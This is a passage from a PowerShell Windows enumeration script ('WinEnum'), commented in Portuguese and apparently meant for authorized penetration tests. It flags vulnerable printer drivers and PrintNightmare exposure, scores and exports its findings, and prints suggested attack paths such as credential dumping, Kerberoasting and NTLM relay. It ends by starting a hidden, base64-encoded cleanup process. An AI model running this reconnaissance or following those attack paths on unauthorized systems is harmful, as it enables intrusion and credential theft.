    try { Get-PrinterPort -ErrorAction SilentlyContinue | Select-Object Name,Description,PrinterHostAddress,PortNumber,SNMPEnabled,SNMPCommunity | Format-Table -AutoSize | Out-File $Out -Append -Encoding utf8 } catch { }

    "=== Analise de drivers vulneraveis ===" | Out-File $Out -Append -Encoding utf8
    $vulnDrivers = @(
        @{ Pattern = 'Lexmark Universal'; CVE = 'CVE-2021-35449'; Desc = 'Lexmark Universal Print Driver LPE' },
        @{ Pattern = 'Canon TR150'; CVE = 'CVE-2021-38085'; Desc = 'Canon TR150 Print Driver LPE' },
        @{ Pattern = 'Ricoh PCL6'; CVE = 'CVE-2019-19363'; Desc = 'Ricoh PCL6 Print Driver LPE' },
        @{ Pattern = 'Brother'; CVE = 'CVE-2024-51978'; Desc = 'Brother default admin password generation' },
        @{ Pattern = 'Epson L6490'; CVE = 'CVE-2024-51978 (variante)'; Desc = 'Epson Web Config default credential (serial como senha)' },
        @{ Pattern = 'Generic / Text Only'; CVE = 'PrintNightmare'; Desc = 'Driver generico frequentemente usado em PoCs' }
    )
    try {
        $drivers = Get-PrinterDriver -ErrorAction SilentlyContinue
        if ($drivers) {
            foreach ($d in $drivers) {
                foreach ($vd in $vulnDrivers) {
                    if ($d.Name -match [regex]::Escape($vd.Pattern) -or $d.Manufacturer -match [regex]::Escape($vd.Pattern)) {
                        "[!] Driver '$($d.Name)' (Fabricante: $($d.Manufacturer)) -> $($vd.CVE): $($vd.Desc)" | Out-File $Out -Append -Encoding utf8
                        Add-Finding -Category "Vulnerable Printer Driver" -Item $d.Name -Detail "$($vd.CVE): $($vd.Desc)" -Severity High
                    }
                }
            }
        }
    } catch { }

    "=== Registro do Spooler ===" | Out-File $Out -Append -Encoding utf8
    foreach ($rp in @("HKLM:\SYSTEM\CurrentControlSet\Control\Print","HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Print","HKLM:\SOFTWARE\Policies\Microsoft\Windows NT\Printers")) { if (Test-Path $rp) { "---- $rp ----" | Out-File $Out -Append -Encoding utf8; try { Get-ItemProperty $rp -ErrorAction SilentlyContinue | Out-File $Out -Append -Encoding utf8 } catch { } } }

    "=== Avaliacao PrintNightmare (CVE-2021-34527 / CVE-2021-1675) ===" | Out-File $Out -Append -Encoding utf8
    $printNightmareRisk = $false
    try {
        $ptp = Get-ItemProperty "HKLM:\SOFTWARE\Policies\Microsoft\Windows NT\Printers\PointAndPrint" -ErrorAction SilentlyContinue
        $restrict = $ptp.RestrictDriverInstallationToAdministrators
        "RestrictDriverInstallationToAdministrators: $restrict" | Out-File $Out -Append -Encoding utf8
        if ($spoolerAvailable -and ($restrict -ne 1)) { $printNightmareRisk = $true }
        $printReg = Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\Print" -ErrorAction SilentlyContinue
        "RpcAuthnLevelPrivacyEnabled: $($printReg.RpcAuthnLevelPrivacyEnabled)" | Out-File $Out -Append -Encoding utf8
        if ($spoolerAvailable -and ($printReg.RpcAuthnLevelPrivacyEnabled -ne 1)) { $printNightmareRisk = $true }
    } catch { }

    if ($spoolerAvailable) {
        $detail = "Estado=Running | StartMode=$spoolerStartMode | Path=$spoolerPath | Pipe=$pipeAvailable | Processo=$spoolerProcess | RPC=$rpcAvailable"
        Add-Finding -Category "Print Spooler" -Item "Spooler disponivel" -Detail $detail -Severity Medium
        if ($printNightmareRisk) { Add-Finding -Category "Print Spooler" -Item "PrintNightmare (CVE-2021-34527) potencial" -Detail "Spooler rodando + mitigacoes ausentes (RestrictDriverInstallationToAdministrators!=1 ou RpcAuthnLevelPrivacyEnabled!=1). Alvo classico de privesc/RCE." -Severity High }
        if ($pipeAvailable) { Add-Finding -Category "Print Spooler" -Item "Pipe spoolss exposto" -Detail "\\.\pipe\spoolss acessivel localmente" -Severity Info }
    } else {
        $detail = "Estado=$spoolerStatus | StartMode=$spoolerStartMode"
        Add-Finding -Category "Print Spooler" -Item "Spooler indisponivel" -Detail $detail -Severity Info
    }
}

# ============================================================
# FINAL -- exportacao de resultados, scoring, dedup e integridade
# ============================================================

# Dedup de findings: remove duplicados por Category+Item+Detail
Write-Host "[*] Deduplicando findings..." -ForegroundColor DarkGray
$FindingsDedup = @()
$FindingsSeen = @{}
foreach ($f in $Findings) {
    $key = "$($f.Category)|$($f.Item)|$($f.Detail)"
    if (-not $FindingsSeen.ContainsKey($key)) {
        $FindingsSeen[$key] = $true
        $FindingsDedup += $f
    }
}
Write-Host "  Achados: $($Findings.Count) -> $($FindingsDedup.Count) (dedup)" -ForegroundColor DarkGray

# Scoring de findings: calcula estatisticas e score de risco
$scoringData = @{
    Critical = 0
    High = 0
    Medium = 0
    Low = 0
    Info = 0
}
foreach ($f in $FindingsDedup) {
    $scoringData[$f.Severity]++
}
$riskScore = ($scoringData.Critical * 100) + ($scoringData.High * 50) + ($scoringData.Medium * 10) + ($scoringData.Low * 2)
$riskLevel = if ($riskScore -ge 500) { 'CRITICO' } elseif ($riskScore -ge 200) { 'ALTO' } elseif ($riskScore -ge 50) { 'MEDIO' } else { 'BAIXO' }

Write-Host "[*] Risk Assessment:" -ForegroundColor DarkGray
Write-Host "  Critical: $($scoringData.Critical) | High: $($scoringData.High) | Medium: $($scoringData.Medium) | Low: $($scoringData.Low) | Info: $($scoringData.Info)" -ForegroundColor DarkGray
Write-Host "  Risk Score: $riskScore ($riskLevel)" -ForegroundColor $(if ($riskLevel -eq 'CRITICO') { 'Red' } elseif ($riskLevel -eq 'ALTO') { 'Yellow' } else { 'Green' })

# Marca o fim da enumeracao no relatorio texto
"=== ENUMERACAO FINALIZADA: $(Get-Date -Format "yyyy-MM-dd HH:mm:ss") ===" | Out-File $Out -Append -Encoding utf8
"[Total de achados: $($FindingsDedup.Count)] [Risk: $riskLevel ($riskScore)]" | Out-File $Out -Append -Encoding utf8
"" | Out-File $Out -Append -Encoding utf8
"=== RESUMO POR SEVERIDADE ===" | Out-File $Out -Append -Encoding utf8
"Critical: $($scoringData.Critical) | High: $($scoringData.High) | Medium: $($scoringData.Medium) | Low: $($scoringData.Low) | Info: $($scoringData.Info)" | Out-File $Out -Append -Encoding utf8
"" | Out-File $Out -Append -Encoding utf8
"=== TOP 10 ACHADOS CRITICOS ===" | Out-File $Out -Append -Encoding utf8
$topCritical = $FindingsDedup | Where-Object { $_.Severity -in @('Critical','High') } | Sort-Object { @{'Critical'=0; 'High'=1}[$_.Severity] } | Select-Object -First 10
foreach ($tc in $topCritical) {
    "[$($tc.Severity)] $($tc.Category) :: $($tc.Item) : $($tc.Detail)" | Out-File $Out -Append -Encoding utf8
}

# Funcao para gerar HTML com tabela colorida de findings
function Export-FindingsToHtml {
    param([string]$OutPath, [array]$Findings, [hashtable]$ScoringData, [int]$RiskScore, [string]$RiskLevel, $HostMeta)

    $html = @"
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <title>WinEnum Report - $($HostMeta.Hostname)</title>
    <style>
        body { font-family: Courier New, monospace; background: #1e1e1e; color: #d4d4d4; margin: 20px; }
        h1 { color: #569cd6; border-bottom: 2px solid #569cd6; padding-bottom: 10px; }
        h2 { color: #4ec9b0; margin-top: 30px; }
        table { border-collapse: collapse; width: 100%; margin: 10px 0; }
        th { background: #2d2d30; color: #569cd6; padding: 10px; text-align: left; border: 1px solid #3e3e42; }
        td { padding: 8px; border: 1px solid #3e3e42; }
        tr:nth-child(even) { background: #252526; }
        tr:hover { background: #2d2d30; }
        .Critical { background: #f44747; color: white; font-weight: bold; }
        .High { background: #dcdcaa; color: black; }
        .Medium { background: #ce9178; color: white; }
        .Low { background: #4ec9b0; color: black; }
        .Info { background: #569cd6; color: white; }
        .meta { background: #2d2d30; padding: 10px; margin: 10px 0; border-left: 3px solid #569cd6; }
        .risk-critical { color: #f44747; font-weight: bold; }
        .risk-high { color: #dcdcaa; font-weight: bold; }
        .risk-medium { color: #ce9178; font-weight: bold; }
        .risk-low { color: #4ec9b0; font-weight: bold; }
    </style>
</head>
<body>
    <h1>WinEnum Enumeration Report</h1>
    <div class="meta">
        <strong>Host:</strong> $($HostMeta.Hostname) | <strong>OS:</strong> $($HostMeta.OS) | <strong>User:</strong> $($HostMeta.User) | <strong>Elevated:</strong> $($HostMeta.Elevated)<br>
        <strong>Timestamp:</strong> $($HostMeta.Timestamp) | <strong>Domain:</strong> $($HostMeta.Domain)
    </div>

    <h2>Risk Assessment</h2>
    <table>
        <tr>
            <th>Risk Level</th>
            <th>Score</th>
            <th>Critical</th>
            <th>High</th>
            <th>Medium</th>
            <th>Low</th>
            <th>Info</th>
        </tr>
        <tr>
            <td class="risk-$($RiskLevel.ToLower())">$RiskLevel</td>
            <td>$RiskScore</td>
            <td>$($ScoringData.Critical)</td>
            <td>$($ScoringData.High)</td>
            <td>$($ScoringData.Medium)</td>
            <td>$($ScoringData.Low)</td>
            <td>$($ScoringData.Info)</td>
        </tr>
    </table>

    <h2>Findings</h2>
    <table>
        <tr>
            <th style="width: 10%;">Timestamp</th>
            <th style="width: 15%;">Category</th>
            <th style="width: 10%;">Severity</th>
            <th style="width: 20%;">Item</th>
            <th style="width: 35%;">Detail</th>
        </tr>
"@

    foreach ($finding in $Findings | Sort-Object { @{'Critical'=0; 'High'=1; 'Medium'=2; 'Low'=3; 'Info'=4}[$_.Severity] }) {
        $html += @"
        <tr>
            <td>$($finding.Timestamp)</td>
            <td>$($finding.Category)</td>
            <td class="$($finding.Severity)">$($finding.Severity)</td>
            <td>$($finding.Item)</td>
            <td>$([System.Security.SecurityElement]::Escape($finding.Detail))</td>
        </tr>
"@
    }

    $html += @"
    </table>
    <p style="text-align: center; color: #858585; margin-top: 50px;">
        Generated by WinEnum v2.0 | Enumeration Toolkit for Authorized Penetration Testing
    </p>
</body>
</html>
"@

    $html | Out-File $OutPath -Encoding utf8
}

# Exporta achados em todos os formatos especificados
try {
    # Metadados do host para contextualizacao dos achados
    $hostMeta = [pscustomobject]@{ Hostname=$hostname; OS="$osCaption $osVersion"; IPs=$ipList; Domain=$env:USERDNSDOMAIN; User="$env:USERDOMAIN\$env:USERNAME"; Elevated=$isElevated; Timestamp=(Get-Date -Format "yyyy-MM-dd HH:mm:ss"); DumpDir=$DumpDir }

    # Exporta JSON
    if ($Format -in @('json','all')) {
        @{ Host = $hostMeta; Findings = $FindingsDedup; Scoring = $scoringData; RiskScore = $riskScore; RiskLevel = $riskLevel } | ConvertTo-Json -Depth 5 | Out-File $OutJson -Encoding utf8
        Write-Host "[+] JSON: $OutJson"
    }

    # Exporta CSV
    if ($Format -in @('csv','all')) {
        if ($FindingsDedup.Count -gt 0) {
            $FindingsDedup | Export-Csv -Path $OutCsv -NoTypeInformation -Encoding UTF8
        } else {
            "Timestamp,Hostname,Category,Severity,Item,Detail" | Out-File $OutCsv -Encoding UTF8
        }
        Write-Host "[+] CSV: $OutCsv"
    }

    # Exporta HTML
    if ($Format -in @('html','all')) {
        Export-FindingsToHtml -OutPath $OutHtml -Findings $FindingsDedup -ScoringData $scoringData -RiskScore $riskScore -RiskLevel $riskLevel -HostMeta $hostMeta
        Write-Host "[+] HTML: $OutHtml"
    }

    # TXT ja foi sendo gerado durante a enumeracao
    Write-Host "[+] TEXT: $Out"

} catch {
    "[ERRO] Falha ao exportar: $($_.Exception.Message)" | Out-File $Out -Append -Encoding utf8
    Write-Host "[!] ERRO ao exportar relatorios: $($_.Exception.Message)" -ForegroundColor Red
}

# Calcula hashes SHA-256 de todos os arquivos de saida e dumps para cadeia de custodia
"" | Out-File $Out -Append -Encoding utf8
"=== CADEIA DE CUSTODIA (SHA-256) ===" | Out-File $Out -Append -Encoding utf8
try {
    foreach ($f in @($Out, $OutJson, $OutCsv, $OutHtml)) {
        if (Test-Path $f -ErrorAction SilentlyContinue) {
            $hash = Get-FileHash -Path $f -Algorithm SHA256
            "[SHA256 $f] $($hash.Hash)" | Out-File $Out -Append -Encoding utf8
            Write-Host "[HASH] $(Split-Path $f -Leaf): $($hash.Hash.Substring(0, 16))..."
        }
    }
    if (Test-Path $DumpDir) {
        Get-ChildItem $DumpDir -File -ErrorAction SilentlyContinue | ForEach-Object {
            $h = Get-FileHash -Path $_.FullName -Algorithm SHA256 -ErrorAction SilentlyContinue
            if ($h) { "[SHA256 $($_.FullName)] $($h.Hash)" | Out-File $Out -Append -Encoding utf8 }
        }
    }
} catch { }

# Executive Summary com attack paths sugeridos
Write-Host ""
Write-Host "=====================================================================" -ForegroundColor Cyan
Write-Host "                    WinEnum Enumeration Complete" -ForegroundColor Cyan
Write-Host "=====================================================================" -ForegroundColor Cyan
Write-Host ""
Write-Host "[*] EXECUTIVE SUMMARY" -ForegroundColor White
Write-Host "    Host     : $hostname ($osCaption)" -ForegroundColor Gray
Write-Host "    User     : $env:USERDOMAIN\$env:USERNAME $(if ($isElevated) {'[ELEVATED]'} else {'[standard]'})" -ForegroundColor Gray
Write-Host "    Domain   : $(if ($env:USERDNSDOMAIN) {$env:USERDNSDOMAIN} else {'N/A (workgroup)'})" -ForegroundColor Gray
Write-Host "    Duration : $([math]::Round(((Get-Date) - $startTime).TotalSeconds, 1))s" -ForegroundColor Gray
Write-Host ""
Write-Host "[*] RISK ASSESSMENT: $riskLevel (Score: $riskScore)" -ForegroundColor $(if ($riskScore -ge 100) {'Red'} elseif ($riskScore -ge 50) {'Yellow'} else {'Green'})
Write-Host "    Critical: $($scoringData.Critical) | High: $($scoringData.High) | Medium: $($scoringData.Medium) | Low: $($scoringData.Low) | Info: $($scoringData.Info)"
Write-Host ""
# Attack path suggestions
$attackPaths = @()
$critFindings = $FindingsDedup | Where-Object { $_.Severity -eq 'Critical' }
$highFindings = $FindingsDedup | Where-Object { $_.Severity -eq 'High' }
if ($critFindings | Where-Object { $_.Category -match 'SAM|LSASS|NTDS|LSA' }) { $attackPaths += "CRED DUMP -> Extrair hashes de SAM/LSASS/NTDS -> PTH/crack" }
if ($critFindings | Where-Object { $_.Category -match 'LAPS' }) { $attackPaths += "LAPS -> Senha de admin local legivel -> lateral movement" }
if ($highFindings | Where-Object { $_.Category -match 'Kerberoast' }) { $attackPaths += "KERBEROAST -> Solicitar TGS -> crack offline -> domain admin" }
if ($highFindings | Where-Object { $_.Category -match 'AS-REP' }) { $attackPaths += "AS-REP ROAST -> Solicitar AS-REP -> crack offline" }
if ($critFindings | Where-Object { $_.Category -match 'Delegation|RBCD' }) { $attackPaths += "DELEGATION ABUSE -> Impersonar admin via S4U/RBCD" }
if ($critFindings | Where-Object { $_.Category -match 'GPP|cpassword' }) { $attackPaths += "GPP CPASSWORD -> Decriptar senha do SYSVOL (MS14-025)" }
if ($highFindings | Where-Object { $_.Category -match 'Dangerous Privilege' -and $_.Item -match 'SeImpersonate|SeAssignPrimary' }) { $attackPaths += "POTATO ATTACK -> SeImpersonate -> SYSTEM via GodPotato/JuicyPotato" }
if ($highFindings | Where-Object { $_.Category -match 'Dangerous Privilege' -and $_.Item -match 'SeBackup' }) { $attackPaths += "BACKUP ABUSE -> SeBackupPrivilege -> Ler SAM/NTDS.dit" }
if ($critFindings | Where-Object { $_.Category -match 'AlwaysInstall' }) { $attackPaths += "MSI ABUSE -> AlwaysInstallElevated -> MSI malicioso como SYSTEM" }
if ($highFindings | Where-Object { $_.Category -match 'Unquoted|Writable Service|Writable PATH' }) { $attackPaths += "SERVICE/PATH HIJACK -> Substituir binario -> exec como SYSTEM" }
if ($highFindings | Where-Object { $_.Category -match 'AD CS' }) { $attackPaths += "AD CS -> Certificado ESCx -> impersonar Domain Admin" }
if ($highFindings | Where-Object { $_.Category -match 'LLMNR|NBT-NS|WPAD|SMB Signing' }) { $attackPaths += "RELAY/POISON -> Responder/ntlmrelayx -> capturar/relay NTLMv2" }
if ($critFindings | Where-Object { $_.Category -match 'AdminSDHolder' }) { $attackPaths += "ADMINSDHOLDER -> Propagar ACL para objetos protegidos -> Domain Admin" }
if ($critFindings | Where-Object { $_.Category -match 'DNS Admin' }) { $attackPaths += "DNSADMIN -> DLL injection no dns.exe -> SYSTEM no DC" }
if ($highFindings | Where-Object { $_.Category -match 'AD Trust' -and $_.Detail -match 'SID Filtering.*DESAB' }) { $attackPaths += "CROSS-FOREST -> SID History injection -> comprometer forest trust" }
if ($critFindings | Where-Object { $_.Category -match 'Docker' }) { $attackPaths += "CONTAINER ESCAPE -> Docker socket acessivel -> host compromise" }
if ($attackPaths.Count -gt 0) {
    Write-Host "[!] SUGGESTED ATTACK PATHS:" -ForegroundColor Red
    foreach ($ap in $attackPaths) { Write-Host "    -> $ap" -ForegroundColor Yellow }
    Write-Host ""
}
# Top MITRE ATT&CK techniques
$mitreHits = $FindingsDedup | Where-Object { $_.MITRE } | Group-Object MITRE | Sort-Object Count -Descending | Select-Object -First 10
if ($mitreHits.Count -gt 0) {
    Write-Host "[*] TOP MITRE ATT&CK TECHNIQUES:" -ForegroundColor Magenta
    foreach ($m in $mitreHits) { Write-Host "    $($m.Name) ($($m.Count) finding(s))" -ForegroundColor Gray }
    Write-Host ""
}
Write-Host "[*] OUTPUT FILES:" -ForegroundColor Cyan
Write-Host "    Text Report : $Out"
Write-Host "    JSON Report : $OutJson"
Write-Host "    CSV Report  : $OutCsv"
Write-Host "    HTML Report : $OutHtml"
Write-Host "    Dumps Dir   : $DumpDir"
Write-Host ""
Write-Host "[!] IMPORTANT: These files contain sensitive data (passwords, hashes, tokens, dumps)."
Write-Host "[!] Delete them when engagement is complete. Never store on personal devices."
Write-Host "=====================================================================" -ForegroundColor Cyan

# Auto-cleanup: se -AutoCleanMin > 0, agenda exclusao automatica dos artefatos
if ($AutoCleanMin -gt 0) {
    Write-Host "[*] Auto-cleanup agendado para $AutoCleanMin minuto(s)..." -ForegroundColor Yellow
    $cleanupScript = @"
Start-Sleep -Seconds $($AutoCleanMin * 60)
`$outDir = '$OutputDir'
if (Test-Path `$outDir) {
    Remove-Item -Path `$outDir -Recurse -Force -ErrorAction SilentlyContinue
    Write-Host "[*] WinEnum: artefatos removidos automaticamente apos $AutoCleanMin minuto(s)" -ForegroundColor Green
}
"@
    $cleanupBytes = [System.Text.Encoding]::Unicode.GetBytes($cleanupScript)
    $cleanupB64 = [Convert]::ToBase64String($cleanupBytes)
    Start-Process powershell.exe -ArgumentList "-NoProfile -WindowStyle Hidden -EncodedCommand $cleanupB64" -WindowStyle Hidden
    Write-Host "[*] Processo de limpeza iniciado em background (PID separado)" -ForegroundColor Yellow
}

# Exit code = risk score (permite automacao: 0=limpo, >0=risco encontrado)
exit $riskScore